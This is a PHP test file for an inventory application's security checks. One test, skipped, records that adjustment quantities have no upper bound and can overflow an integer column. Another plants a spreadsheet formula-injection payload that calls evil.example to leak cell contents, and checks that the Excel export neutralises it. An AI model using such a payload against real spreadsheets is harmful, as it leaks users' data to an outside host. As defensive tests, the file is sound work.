<?php

use App\Enums\AdjustmentType;
use App\Livewire\Inventory\AdjustmentCreateForm;
use App\Livewire\Monitoring\TransactionHistory;
use App\Models\InventoryAdjustments;
use App\Models\InventoryBatches;
use App\Models\InventoryCategories;
use App\Models\InventoryItems;
use App\Models\StockReceipts;
use App\Models\StorageLocations;
use App\Models\Suppliers;
use App\Models\User;
use Livewire\Livewire;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;

beforeEach(function () {
    $this->user = User::factory()->create();
    $this->actingAs($this->user);

    InventoryCategories::factory()->create();

    $receipt = StockReceipts::create([
        'supplier_id' => Suppliers::factory()->create()->id,
        'received_by' => $this->user->id,
        'reference_number' => 'DR-SEC-001',
        'received_date' => today(),
        'delivery_date' => now(),
        'status' => 'complete_delivery',
    ]);

    $this->batch = InventoryBatches::create([
        'inventory_item_id' => InventoryItems::factory()->create()->id,
        'stock_receipt_id' => $receipt->id,
        'storage_location_id' => StorageLocations::factory()->create()->id,
        'batch_number' => 'BAT-SEC-1',
        'lot_number' => 'LOT-SEC-1',
        'received_qty' => 100,
        'remaining_qty' => 80,
        'received_at' => now(),
        'unit_cost' => 10,
    ]);
});

test('a count correction cannot set a batch to an absurd quantity', function () {
    Livewire::test(AdjustmentCreateForm::class)
        ->set('form.type', AdjustmentType::CountCorrection->value)
        ->set('form.batch_id', $this->batch->id)
        ->set('form.quantity', 2_000_000_000_000)
        ->set('form.reason', 'Crafted request')
        ->set('form.approved_by', 'Nobody')
        ->call('save')
        ->assertHasErrors('form.quantity');

    expect(InventoryAdjustments::count())->toBe(0)
        ->and($this->batch->fresh()->remaining_qty)->toBe(80);
})->skip('Open: adjustment (and receiving) quantities have no upper bound; a crafted value overflows the 32-bit integer column on MySQL/Postgres.');

test('the transaction Excel export neutralises spreadsheet formulas', function () {
    $payload = '=HYPERLINK("https://evil.example/?d="&A1,"Open")';

    Livewire::test(AdjustmentCreateForm::class)
        ->set('form.type', AdjustmentType::Damage->value)
        ->set('form.batch_id', $this->batch->id)
        ->set('form.quantity', 1)
        ->set('form.reason', $payload)
        ->set('form.approved_by', 'Mark Supervisor')
        ->call('save')
        ->assertHasNoErrors();

    $component = Livewire::withoutLazyLoading()->test(TransactionHistory::class)
        ->call('exportXlsx')
        ->assertFileDownloaded();

    $path = tempnam(sys_get_temp_dir(), 'txn');
    file_put_contents($path, base64_decode($component->effects['download']['content']));

    $workbook = IOFactory::createReader('Xlsx')->load($path);
    @unlink($path);

    $cells = [];

    foreach ($workbook->getAllSheets() as $sheet) {
        foreach ($sheet->getCellCollection()->getCoordinates() as $coordinate) {
            $cell = $sheet->getCell($coordinate);

            if (str_contains((string) $cell->getValue(), 'HYPERLINK')) {
                $cells[] = $cell;
            }
        }
    }

    expect($cells)->not->toBeEmpty();

    foreach ($cells as $cell) {
        expect($cell->getDataType())->toBe(DataType::TYPE_STRING)
            ->and((string) $cell->getValue())->not->toStartWith('=');
    }
});
